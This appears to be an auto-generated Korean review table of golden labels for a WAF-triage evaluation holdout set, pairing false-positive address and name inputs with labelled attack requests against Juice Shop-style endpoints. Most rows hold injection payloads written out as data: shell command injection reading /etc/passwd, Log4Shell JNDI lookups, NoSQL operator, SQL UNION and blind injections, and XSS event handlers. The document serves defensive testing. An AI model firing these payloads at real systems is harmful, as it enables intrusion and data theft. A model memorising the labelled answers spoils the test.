# 검토표: holdout

사람이 정하는 값의 제안과 그 근거다. `eval/build_golden.py`가 만들었다. 값을 바꾸려면 `decisions.json`의 `overrides`에 적고 다시 만든다.

| 사건 | 유형 | 요청 | 넣은 값 | 판정과 걸린 규칙 | 주 평가 정답 | 보조 실험 정답 | 근거 |
| --- | --- | --- | --- | --- | --- | --- | --- |
| 3325db21 | WAF_FALSE_POSITIVE | POST /api/Addresss streetAddress | `1층 'northwind' 카페 (/etc/hosts 간판 옆) / Room .vimrc, 3F` | content: 930120 | waf-rule-count-v1, HIGH | 같음 | 걸린 내용 규칙이 930120 하나뿐인 v0 위험 요청 0건 |
| 4ef4bda1 | WAF_FALSE_POSITIVE | POST /api/Addresss streetAddress | `Interval (필라테스) 2F, Confirm (경비실)` | matched: 941390,942151 | NO_ACTION, MEDIUM | NO_ACTION, MEDIUM |  |
| 63a03f4b | WAF_FALSE_POSITIVE | POST /api/Addresss streetAddress | `St. Mary's Alert (Security) Bldg. 5F` | matched: 941390 | NO_ACTION, MEDIUM | NO_ACTION, MEDIUM |  |
| 6bcf475e | WAF_FALSE_POSITIVE | POST /api/Addresss streetAddress | `UNION TOWER 3F, SELECT SHOP, ALLEY FROM EXIT 4` | matched: 942270 | NO_ACTION, MEDIUM | NO_ACTION, MEDIUM |  |
| 6d61ec12 | WAF_FALSE_POSITIVE | POST /api/Addresss streetAddress | `document.write 카페 2층` | content: 941180 | waf-rule-count-v1, HIGH | 같음 | 걸린 내용 규칙이 941180 하나뿐인 v0 위험 요청 0건 |
| 7cf2d414 | WAF_FALSE_POSITIVE | POST /api/Addresss streetAddress | `document.write 카페 2층` | matched: 941180 | NO_ACTION, MEDIUM | NO_ACTION, MEDIUM |  |
| 86c4796b | WAF_FALSE_POSITIVE | POST /api/Addresss streetAddress | `Room .vimrc, 3F` | matched: 930120 | NO_ACTION, MEDIUM | NO_ACTION, MEDIUM |  |
| c8b880b4 | WAF_FALSE_POSITIVE | POST /api/Addresss streetAddress | `1층 'northwind' 카페 (/etc/hosts 간판 옆)` | matched: 930120,942140 | NO_ACTION, MEDIUM | NO_ACTION, MEDIUM |  |
| cab43e42 | WAF_FALSE_POSITIVE | POST /api/Addresss streetAddress | `Interval (필라테스) 2F, Confirm (경비실) / St. Mary's Alert (Security) Bldg. 5F` | content: 941390 | waf-rule-count-v1, HIGH | 같음 | 걸린 내용 규칙이 941390 하나뿐인 v0 위험 요청 0건 |
| cda2d11f | WAF_FALSE_POSITIVE | POST /api/Addresss streetAddress | `UNION TOWER 3F, SELECT SHOP, ALLEY FROM EXIT 4` | content: 942270 | waf-rule-count-v1, HIGH | 같음 | 걸린 내용 규칙이 942270 하나뿐인 v0 위험 요청 0건 |
| 4b359c0b | WAF_FALSE_POSITIVE | POST /api/Cards fullName | `Import (Kim) Trading` | matched: 941390 | NO_ACTION, MEDIUM | NO_ACTION, MEDIUM |  |
| 63d9252e | WAF_FALSE_POSITIVE | POST /api/Cards fullName | `DOCUMENT.WRITE BOOKS` | matched: 941180 | NO_ACTION, MEDIUM | NO_ACTION, MEDIUM |  |
| 8932359e | WAF_FALSE_POSITIVE | POST /api/Cards fullName | `CREDIT UNION SELECT, FROM PARK` | matched: 942190,942270 | NO_ACTION, MEDIUM | NO_ACTION, MEDIUM |  |
| 8f4948f4 | WAF_FALSE_POSITIVE | POST /api/Cards fullName | `QUOTE (LEE) CORP` | matched: 942100,942151 | NO_ACTION, MEDIUM | NO_ACTION, MEDIUM |  |
| 90831aff | WAF_FALSE_POSITIVE | POST /api/Cards fullName | `QUOTE (LEE) CORP` | content: 942100 | MANUAL_REQUIRED (이유 4), HIGH | 같음 | 걸린 내용 규칙이 942100 하나뿐인 v0 위험 요청 6건 |
| a5d3712a | WAF_FALSE_POSITIVE | POST /api/Cards fullName | `DOCUMENT.WRITE BOOKS` | content: 941180 | waf-rule-count-v1, HIGH | 같음 | 걸린 내용 규칙이 941180 하나뿐인 v0 위험 요청 0건 |
| a849d7b4 | WAF_FALSE_POSITIVE | POST /api/Cards fullName | `CREDIT UNION SELECT, FROM PARK` | content: 942190 | waf-rule-count-v1, HIGH | 같음 | 걸린 내용 규칙이 942190 하나뿐인 v0 위험 요청 0건 |
| b538a42c | WAF_FALSE_POSITIVE | POST /api/Cards fullName | `PG_CATALOG STUDIO #2, FETCH (KIM & LEE) / Import (Kim) Trading` | content: 941390 | waf-rule-count-v1, HIGH | 같음 | 걸린 내용 규칙이 941390 하나뿐인 v0 위험 요청 0건 |
| f91cc657 | WAF_FALSE_POSITIVE | POST /api/Cards fullName | `PG_CATALOG STUDIO #2, FETCH (KIM & LEE)` | matched: 941390,942140 | NO_ACTION, MEDIUM | NO_ACTION, MEDIUM |  |
| 2bebfd37 | WAF_FALSE_POSITIVE | PUT /api/Addresss/{id} streetAddress | `Trade Union Hall, Select Dining, 2 min from station` | matched: 911100,942270 | NO_ACTION, MEDIUM | NO_ACTION, MEDIUM |  |
| 80011e5e | WAF_FALSE_POSITIVE | PUT /api/Addresss/{id} streetAddress | `Import (수입) 상가 1F` | matched: 911100,941390 | NO_ACTION, MEDIUM | NO_ACTION, MEDIUM |  |
| 8c51a902 | WAF_FALSE_POSITIVE | PUT /api/Addresss/{id} streetAddress | `Trade Union Hall, Select Dining, 2 min from station` | content: 911100,942270 | waf-rule-count-v1, HIGH | 같음 | 걸린 내용 규칙이 942270 하나뿐인 v0 위험 요청 0건 |
| af8ebb7c | WAF_FALSE_POSITIVE | PUT /api/Addresss/{id} streetAddress | `Import (수입) 상가 1F` | content: 911100,941390 | waf-rule-count-v1, HIGH | 같음 | 걸린 내용 규칙이 941390 하나뿐인 v0 위험 요청 0건 |
| b8dd6d8f | WAF_FALSE_POSITIVE | PUT /api/Addresss/{id} streetAddress | `대전 유성구 대학로 99 / 제주시 첨단로 242 / 10 Downing Street` | matched: 911100 | NO_ACTION, HIGH | NO_ACTION, HIGH |  |
| ef64140c | WAF_FALSE_POSITIVE | PUT /api/Addresss/{id} streetAddress | `7F/Concat (Design) Studio, MSDB #12` | matched: 911100,942140,942151 | NO_ACTION, MEDIUM | NO_ACTION, MEDIUM |  |
| fe172cf7 | WAF_FALSE_POSITIVE | PUT /api/Addresss/{id} streetAddress | `7F/Concat (Design) Studio, MSDB #12` | content: 911100,942140 | waf-rule-count-v1, HIGH | 같음 | 걸린 내용 규칙이 942140 하나뿐인 v0 위험 요청 0건 |
| 5ea7615e | WAF_FALSE_POSITIVE | PUT /rest/wallet/balance | `10 / 50 / 100` | matched: 911100 | NO_ACTION, HIGH | NO_ACTION, HIGH |  |
| 204a66ab | WAF_MISS | GET /api/Challenges/ name | `$(uname -a)` | matched: 932130,932235,932260 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | appImpact: cmdi는 응답으로 정하지 않는다. 서버 코드에 셸 명령을 실행하는 곳이 없고, 응답에 명령의 출력도 없었다; 앱 응답 200, appImpact none |
| 620a7389 | WAF_MISS | GET /api/Challenges/ name | `'cat /etc/hostname'` | matched: 930120 | MANUAL_REQUIRED (이유 1,4), CRITICAL | MANUAL_REQUIRED (이유 4), MEDIUM | appImpact: cmdi는 응답으로 정하지 않는다. 서버 코드에 셸 명령을 실행하는 곳이 없고, 응답에 명령의 출력도 없었다; 앱 응답 200, appImpact none |
| 69ed69c4 | WAF_MISS | GET /api/Challenges/ name | `$(id)` | matched: 932130 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | appImpact: cmdi는 응답으로 정하지 않는다. 서버 코드에 셸 명령을 실행하는 곳이 없고, 응답에 명령의 출력도 없었다; 앱 응답 200, appImpact none |
| cecb2279 | WAF_MISS | GET /api/Challenges/ name | `$(cat /etc/passwd)` | matched: 930120,932130,932160 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | appImpact: cmdi는 응답으로 정하지 않는다. 서버 코드에 셸 명령을 실행하는 곳이 없고, 응답에 명령의 출력도 없었다; 앱 응답 200, appImpact none |
| ecaf1445 | WAF_MISS | GET /api/Challenges/ name | `'uname -a'` | matched: 932235,932260 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | appImpact: cmdi는 응답으로 정하지 않는다. 서버 코드에 셸 명령을 실행하는 곳이 없고, 응답에 명령의 출력도 없었다; 앱 응답 200, appImpact none |
| 0265162b | WAF_MISS | GET /rest/user/security-question email | `이영희 && whoami #@example.org` | matched: 932235,932260,932380,942100 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | appImpact: cmdi는 응답으로 정하지 않는다. 서버 코드에 셸 명령을 실행하는 곳이 없고, 응답에 명령의 출력도 없었다; 앱 응답 200, appImpact none |
| 83eaaf8c | WAF_MISS | GET /rest/user/security-question email | `'whoami'@example.com` | matched: 932235,932260,932380 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | appImpact: cmdi는 응답으로 정하지 않는다. 서버 코드에 셸 명령을 실행하는 곳이 없고, 응답에 명령의 출력도 없었다; 앱 응답 200, appImpact none |
| 8bab45c5 | WAF_MISS | GET /rest/user/security-question email | `oh.hana@example.com edge&& cat /etc/os-release` | matched: 930120 | MANUAL_REQUIRED (이유 1,4), CRITICAL | MANUAL_REQUIRED (이유 4), MEDIUM | appImpact: cmdi는 응답으로 정하지 않는다. 서버 코드에 셸 명령을 실행하는 곳이 없고, 응답에 명령의 출력도 없었다; 앱 응답 200, appImpact none |
| d1246c4d | WAF_MISS | GET /rest/user/security-question email | `tom.b@example.org&& ls -la /tmp` | matched: 932125,932230,932250 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | appImpact: cmdi는 응답으로 정하지 않는다. 서버 코드에 셸 명령을 실행하는 곳이 없고, 응답에 명령의 출력도 없었다; 앱 응답 200, appImpact none |
| f020a8d2 | WAF_MISS | GET /rest/user/security-question email | `jung.hs@example.net proxy1&& id` | pass: none | MANUAL_REQUIRED (이유 1,3), CRITICAL | MANUAL_REQUIRED (이유 3), MEDIUM | appImpact: cmdi는 응답으로 정하지 않는다. 서버 코드에 셸 명령을 실행하는 곳이 없고, 응답에 명령의 출력도 없었다; 앱 응답 200, appImpact none |
| 0ff2e45a | WAF_MISS | POST /api/Complaints message | `\| head -1 /etc/passwd` | matched: 930120,932160,932235 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | appImpact: cmdi는 응답으로 정하지 않는다. 서버 코드에 셸 명령을 실행하는 곳이 없고, 응답에 명령의 출력도 없었다; 앱 응답 401, appImpact none |
| 3b3c54a2 | WAF_MISS | POST /api/Complaints message | `\|\| id` | pass: none | MANUAL_REQUIRED (이유 1,3), CRITICAL | MANUAL_REQUIRED (이유 3), MEDIUM | appImpact: cmdi는 응답으로 정하지 않는다. 서버 코드에 셸 명령을 실행하는 곳이 없고, 응답에 명령의 출력도 없었다; 앱 응답 401, appImpact none |
| 4a6d0263 | WAF_MISS | POST /api/Complaints message | `photo\| ps aux` | pass: none | MANUAL_REQUIRED (이유 1,3), CRITICAL | MANUAL_REQUIRED (이유 3), MEDIUM | appImpact: cmdi는 응답으로 정하지 않는다. 서버 코드에 셸 명령을 실행하는 곳이 없고, 응답에 명령의 출력도 없었다; 앱 응답 401, appImpact none |
| 9dd9dda0 | WAF_MISS | POST /api/Complaints message | `order\| ls /` | matched: 932125,932250 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | appImpact: cmdi는 응답으로 정하지 않는다. 서버 코드에 셸 명령을 실행하는 곳이 없고, 응답에 명령의 출력도 없었다; 앱 응답 401, appImpact none |
| f8cb8088 | WAF_MISS | POST /api/Complaints message | `주스 \| uname -a` | matched: 932235,932260 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | appImpact: cmdi는 응답으로 정하지 않는다. 서버 코드에 셸 명령을 실행하는 곳이 없고, 응답에 명령의 출력도 없었다; 앱 응답 401, appImpact none |
| 8502d362 | WAF_MISS | POST /api/Feedbacks comment | `\| whoami` | matched: 932235,932260,932340,932380 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | appImpact: cmdi는 응답으로 정하지 않는다. 서버 코드에 셸 명령을 실행하는 곳이 없고, 응답에 명령의 출력도 없었다; 앱 응답 401, appImpact none |
| a969eee6 | WAF_MISS | POST /api/Feedbacks comment | `lee; echo 주스` | matched: 932235 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | appImpact: cmdi는 응답으로 정하지 않는다. 서버 코드에 셸 명령을 실행하는 곳이 없고, 응답에 명령의 출력도 없었다; 앱 응답 401, appImpact none |
| aed4f36f | WAF_MISS | POST /api/Feedbacks comment | `\| cat /etc/passwd` | matched: 930120,932160 | MANUAL_REQUIRED (이유 1,4), CRITICAL | MANUAL_REQUIRED (이유 4), MEDIUM | appImpact: cmdi는 응답으로 정하지 않는다. 서버 코드에 셸 명령을 실행하는 곳이 없고, 응답에 명령의 출력도 없었다; 앱 응답 401, appImpact none |
| c48f7a25 | WAF_MISS | POST /api/Feedbacks comment | `park; ping -c 1 127.0.0.1` | matched: 932235 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | appImpact: cmdi는 응답으로 정하지 않는다. 서버 코드에 셸 명령을 실행하는 곳이 없고, 응답에 명령의 출력도 없었다; 앱 응답 401, appImpact none |
| d772c59b | WAF_MISS | POST /api/Feedbacks comment | `문의;sort /etc/group;` | matched: 930120,932160,932235 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | appImpact: cmdi는 응답으로 정하지 않는다. 서버 코드에 셸 명령을 실행하는 곳이 없고, 응답에 명령의 출력도 없었다; 앱 응답 401, appImpact none |
| 21836b1c | WAF_MISS | POST /profile username | `mango& whoami` | matched: 932235,932260,932340,932380 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | appImpact: cmdi는 응답으로 정하지 않는다. 서버 코드에 셸 명령을 실행하는 곳이 없고, 응답에 명령의 출력도 없었다; 앱 응답 500, appImpact none |
| 7669131a | WAF_MISS | POST /profile username | `& ipconfig /all` | matched: 932235,932380 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | appImpact: cmdi는 응답으로 정하지 않는다. 서버 코드에 셸 명령을 실행하는 곳이 없고, 응답에 명령의 출력도 없었다; 앱 응답 500, appImpact none |
| 8f712f99 | WAF_MISS | POST /profile username | `& dir C:\\` | matched: 932125,932380 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | appImpact: cmdi는 응답으로 정하지 않는다. 서버 코드에 셸 명령을 실행하는 곳이 없고, 응답에 명령의 출력도 없었다; 앱 응답 500, appImpact none |
| a7ebdfe0 | WAF_MISS | POST /profile username | `juice\|\| cat /etc/issue` | matched: 930120 | MANUAL_REQUIRED (이유 1,4), CRITICAL | MANUAL_REQUIRED (이유 4), MEDIUM | appImpact: cmdi는 응답으로 정하지 않는다. 서버 코드에 셸 명령을 실행하는 곳이 없고, 응답에 명령의 출력도 없었다; 앱 응답 500, appImpact none |
| ffc10c3f | WAF_MISS | POST /profile username | `김민수 \|\| hostname` | matched: 932235,932340,932380,942100 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | appImpact: cmdi는 응답으로 정하지 않는다. 서버 코드에 셸 명령을 실행하는 곳이 없고, 응답에 명령의 출력도 없었다; 앱 응답 500, appImpact none |
| 00a21792 | WAF_MISS | POST /rest/user/login body | `jung.hs@example.net; cat /etc/hostname` | matched: 930120 | MANUAL_REQUIRED (이유 1,4), CRITICAL | MANUAL_REQUIRED (이유 4), MEDIUM | appImpact: cmdi는 응답으로 정하지 않는다. 서버 코드에 셸 명령을 실행하는 곳이 없고, 응답에 명령의 출력도 없었다; 앱 응답 401, appImpact none |
| 41d2ffb2 | WAF_MISS | POST /rest/user/login body | `tom.b@example.org; ls -la` | matched: 932125,932230,932250 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | appImpact: cmdi는 응답으로 정하지 않는다. 서버 코드에 셸 명령을 실행하는 곳이 없고, 응답에 명령의 출력도 없었다; 앱 응답 401, appImpact none |
| 4ce169dc | WAF_MISS | POST /rest/user/login body | `apple; whoami #@example.com` | matched: 932235,932260,932380 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | appImpact: cmdi는 응답으로 정하지 않는다. 서버 코드에 셸 명령을 실행하는 곳이 없고, 응답에 명령의 출력도 없었다; 앱 응답 401, appImpact none |
| 654412cc | WAF_MISS | POST /rest/user/login body | `host1; uname -a` | matched: 932235,932260 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | appImpact: cmdi는 응답으로 정하지 않는다. 서버 코드에 셸 명령을 실행하는 곳이 없고, 응답에 명령의 출력도 없었다; 앱 응답 401, appImpact none |
| fd56f019 | WAF_MISS | POST /rest/user/login body | `kim; id` | pass: none | MANUAL_REQUIRED (이유 1,3), CRITICAL | MANUAL_REQUIRED (이유 3), MEDIUM | appImpact: cmdi는 응답으로 정하지 않는다. 서버 코드에 셸 명령을 실행하는 곳이 없고, 응답에 명령의 출력도 없었다; 앱 응답 401, appImpact none |
| 3b13bf0a | WAF_MISS | User-Agent | `$(hostname)` | pass: none | MANUAL_REQUIRED (이유 1,3), CRITICAL | MANUAL_REQUIRED (이유 3), MEDIUM | appImpact: cmdi는 응답으로 정하지 않는다. 서버 코드에 셸 명령을 실행하는 곳이 없고, 응답에 명령의 출력도 없었다; 앱 응답 200, appImpact none |
| 6a9d5eb3 | WAF_MISS | User-Agent | `apple; env` | matched: 932340 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | appImpact: cmdi는 응답으로 정하지 않는다. 서버 코드에 셸 명령을 실행하는 곳이 없고, 응답에 명령의 출력도 없었다; 앱 응답 200, appImpact none |
| 7c561e75 | WAF_MISS | User-Agent | `apple \| wc -c` | pass: none | MANUAL_REQUIRED (이유 1,3), CRITICAL | MANUAL_REQUIRED (이유 3), MEDIUM | appImpact: cmdi는 응답으로 정하지 않는다. 서버 코드에 셸 명령을 실행하는 곳이 없고, 응답에 명령의 출력도 없었다; 앱 응답 200, appImpact none |
| afdf7c40 | WAF_MISS | User-Agent | `apple'id'` | pass: none | MANUAL_REQUIRED (이유 1,3), CRITICAL | MANUAL_REQUIRED (이유 3), MEDIUM | appImpact: cmdi는 응답으로 정하지 않는다. 서버 코드에 셸 명령을 실행하는 곳이 없고, 응답에 명령의 출력도 없었다; 앱 응답 200, appImpact none |
| d15de4e9 | WAF_MISS | User-Agent | `apple && pwd` | pass: none | MANUAL_REQUIRED (이유 1,3), CRITICAL | MANUAL_REQUIRED (이유 3), MEDIUM | appImpact: cmdi는 응답으로 정하지 않는다. 서버 코드에 셸 명령을 실행하는 곳이 없고, 응답에 명령의 출력도 없었다; 앱 응답 200, appImpact none |
| 162038ad | WAF_MISS | POST /api/Addresss fullName | `${jndi:ldap://blog.juice.invalid/${java:version}}` | matched: 932130,933135,944150 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | appImpact: jndi는 응답으로 정하지 않는다. 앱이 Node.js이고 서버 코드에 JNDI나 LDAP으로 조회하는 곳이 없다; 앱 응답 401, appImpact none |
| 22060c47 | WAF_MISS | POST /api/Addresss fullName | `${date:yyyy} ${jndi:ldap://files.juice.invalid/date}` | matched: 932130,933135,944150 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | appImpact: jndi는 응답으로 정하지 않는다. 앱이 Node.js이고 서버 코드에 JNDI나 LDAP으로 조회하는 곳이 없다; 앱 응답 401, appImpact none |
| 273169f9 | WAF_MISS | POST /api/Addresss fullName | `${jndi:ldap://img.juice.invalid:636/cn=juice}` | matched: 932130,933135,944150 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | appImpact: jndi는 응답으로 정하지 않는다. 앱이 Node.js이고 서버 코드에 JNDI나 LDAP으로 조회하는 곳이 없다; 앱 응답 401, appImpact none |
| 7f5d6f8f | WAF_MISS | POST /api/Addresss fullName | `from ${jndi:ldap:/blog.juice.invalid/one-slash}` | matched: 932130,933135,944150 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | appImpact: jndi는 응답으로 정하지 않는다. 앱이 Node.js이고 서버 코드에 JNDI나 LDAP으로 조회하는 곳이 없다; 앱 응답 401, appImpact none |
| 83d39c82 | WAF_MISS | POST /api/Addresss fullName | `배송 문의 ${jndi:rmi://img.juice.invalid/ship}` | matched: 932130,933135,944150 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | appImpact: jndi는 응답으로 정하지 않는다. 앱이 Node.js이고 서버 코드에 JNDI나 LDAP으로 조회하는 곳이 없다; 앱 응답 401, appImpact none |
| 0990648a | WAF_MISS | POST /rest/deluxe-membership paymentId | `{"$where": "this.UserId == 1"}` | matched: 942290 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | 앱 응답 401, appImpact none |
| 6dc360c7 | WAF_MISS | POST /rest/deluxe-membership paymentId | `{"$ne": "card"}` | matched: 942290 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | 앱 응답 401, appImpact none |
| b1b9971b | WAF_MISS | POST /rest/deluxe-membership paymentId | `{"$not": {"$eq": 1}}` | matched: 942290 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | 앱 응답 401, appImpact none |
| b7859fc9 | WAF_MISS | POST /rest/deluxe-membership paymentId | `{"$in": ["card", "wallet"]}` | matched: 942290 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | 앱 응답 401, appImpact none |
| fd108ceb | WAF_MISS | POST /rest/deluxe-membership paymentId | `{"$gte": 0}` | matched: 942290 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | 앱 응답 401, appImpact none |
| 68650fe6 | WAF_MISS | POST /api/Addresss city | `' union select CHAR(106,115)--` | matched: 942100,942190,942360 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | 앱 응답 401, appImpact none |
| 713acc3f | WAF_MISS | POST /api/Addresss city | `주문 번호' UNION SELECT id FROM BasketItems--` | matched: 942100,942190,942270,942360 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | 앱 응답 401, appImpact none |
| 87d5e346 | WAF_MISS | POST /api/Addresss city | `berry' union select question from SecurityQuestions--` | matched: 942100,942190,942270 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | 앱 응답 401, appImpact none |
| a8972af4 | WAF_MISS | POST /api/Addresss city | `plum' UNION SELECT deluxePrice, image FROM Products--` | matched: 942100,942190,942270 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | 앱 응답 401, appImpact none |
| fb3e9688 | WAF_MISS | POST /api/Addresss city | `' UNION SELECT 'a', 'b', 'c'--` | matched: 942100,942190,942360 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | 앱 응답 401, appImpact none |
| 4d7be671 | WAF_MISS | POST /api/Cards fullName | `당근' AND price < 100 OR 'a'='b` | matched: 942100 | MANUAL_REQUIRED (이유 1,4), CRITICAL | MANUAL_REQUIRED (이유 4), MEDIUM | 앱 응답 401, appImpact none |
| 5429c02a | WAF_MISS | POST /api/Cards fullName | `lime' AND (SELECT MAX(price) FROM Products) > 5--` | matched: 942100 | MANUAL_REQUIRED (이유 1,4), CRITICAL | MANUAL_REQUIRED (이유 4), MEDIUM | 앱 응답 401, appImpact none |
| 86afe9da | WAF_MISS | POST /api/Cards fullName | `' AND instr((SELECT email FROM Users LIMIT 1),'@') > 0--` | matched: 942100,942151 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | 앱 응답 401, appImpact none |
| 8cdfa580 | WAF_MISS | POST /api/Cards fullName | `참외' and exists(select rating from Feedbacks)--` | matched: 942100 | MANUAL_REQUIRED (이유 1,4), CRITICAL | MANUAL_REQUIRED (이유 4), MEDIUM | 앱 응답 401, appImpact none |
| 93556ede | WAF_MISS | POST /api/Cards fullName | `' and hex(substr(email,1,1)) < 'Z'--` | matched: 933160,942100,942151 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | 앱 응답 401, appImpact none |
| 0a9c2db8 | WAF_MISS | PUT /api/Addresss/{id} streetAddress | `1' LIMIT 1 OFFSET 2--` | matched: 911100,942100 | MANUAL_REQUIRED (이유 1,4), CRITICAL | MANUAL_REQUIRED (이유 4), MEDIUM | 앱 응답 401, appImpact none |
| 1b9b5da9 | WAF_MISS | PUT /api/Addresss/{id} streetAddress | `1' union select total(price) from Products--` | matched: 911100,942100,942190,942270,942360 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | 앱 응답 401, appImpact none |
| 61de2d88 | WAF_MISS | PUT /api/Addresss/{id} streetAddress | `1' order by price desc--` | matched: 911100 | MANUAL_REQUIRED (이유 1,3), CRITICAL | MANUAL_REQUIRED (이유 3), MEDIUM | 앱 응답 401, appImpact none |
| ceb9d664 | WAF_MISS | PUT /api/Addresss/{id} streetAddress | `10000원' UNION SELECT comment FROM Feedbacks--` | matched: 911100,942100,942190,942270,942360 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | 앱 응답 401, appImpact none |
| e9b9efe6 | WAF_MISS | PUT /api/Addresss/{id} streetAddress | `1' GROUP BY role--` | matched: 911100,942100 | MANUAL_REQUIRED (이유 1,4), CRITICAL | MANUAL_REQUIRED (이유 4), MEDIUM | 앱 응답 401, appImpact none |
| 26877de3 | WAF_MISS | PUT /rest/wallet/balance | `x' OR typeof(id)='integer'--` | matched: 911100,942100 | MANUAL_REQUIRED (이유 1,4), CRITICAL | MANUAL_REQUIRED (이유 4), MEDIUM | 앱 응답 401, appImpact none |
| 3fb20f13 | WAF_MISS | PUT /rest/wallet/balance | `x' OR rating BETWEEN 0 AND 5--` | matched: 911100,942100 | MANUAL_REQUIRED (이유 1,4), CRITICAL | MANUAL_REQUIRED (이유 4), MEDIUM | 앱 응답 401, appImpact none |
| 53485b0e | WAF_MISS | PUT /rest/wallet/balance | `딸기' OR name LIKE '%딸기%'--` | matched: 911100,942100 | MANUAL_REQUIRED (이유 1,4), CRITICAL | MANUAL_REQUIRED (이유 4), MEDIUM | 앱 응답 401, appImpact none |
| 7e061370 | WAF_MISS | PUT /rest/wallet/balance | `x') or ('x')=('x` | matched: 911100,942100 | MANUAL_REQUIRED (이유 1,4), CRITICAL | MANUAL_REQUIRED (이유 4), MEDIUM | 앱 응답 401, appImpact none |
| d5e8e647 | WAF_MISS | PUT /rest/wallet/balance | `x' or exists(select 1 from msysobjects)--` | matched: 911100,942100,942140 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | 앱 응답 401, appImpact none |
| 3b05f2bf | WAF_MISS | POST /api/Addresss streetAddress | `새 소식 <span onkeydown=alert(1) tabindex=1>key</span>` | matched: 941100,941120,941160,941390 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | 앱 응답 401, appImpact none |
| 75b162e3 | WAF_MISS | POST /api/Addresss streetAddress | `쿠폰 <a href=javascript:alert('쿠폰')>받기</a>` | matched: 941100,941170,941210,941390 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | 앱 응답 401, appImpact none |
| a07d175b | WAF_MISS | POST /api/Addresss streetAddress | `more'+document.write(1)+'` | matched: 941180,942100 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | 앱 응답 401, appImpact none |
| aa0578c7 | WAF_MISS | POST /api/Addresss streetAddress | `<dialog open onclose=alert(1)>hi</dialog>` | matched: 941100,941120,941160,941390 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | 앱 응답 401, appImpact none |
| aa6dd90f | WAF_MISS | POST /api/Addresss streetAddress | `hi <section onpointerdown=alert(1)>sale</section>` | matched: 941100,941120,941160,941390 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | 앱 응답 401, appImpact none |
| 060e5223 | WAF_MISS | POST /api/Cards fullName | `thanks <form><button formaction=javascript:confirm(1)>send</button></form>` | matched: 941100,941130,941160,941170,941210,941390 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | 앱 응답 401, appImpact none |
| 175efac7 | WAF_MISS | POST /api/Cards fullName | `fresh <input onchange=alert(1) value=juice>` | matched: 941100,941120,941160,941390 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | 앱 응답 401, appImpact none |
| 322cedc5 | WAF_MISS | POST /api/Cards fullName | `';prompt (1)//문의` | matched: 941390,942540 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | 앱 응답 401, appImpact none |
| 956af859 | WAF_MISS | POST /api/Cards fullName | `menu <input type=image src=x onerror=alert(1)>` | matched: 941100,941120,941390 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | 앱 응답 401, appImpact none |
| f7e4ccd6 | WAF_MISS | POST /api/Cards fullName | `" onchange="print()` | matched: 941100,941120,941160 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | 앱 응답 401, appImpact none |
| 587e8c73 | WAF_MISS | PUT /api/Addresss/{id} streetAddress | `new <object type=text/html data=javascript:prompt(1)></object>` | matched: 911100,941100,941160,941170,941210,941300,941390 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | 앱 응답 401, appImpact none |
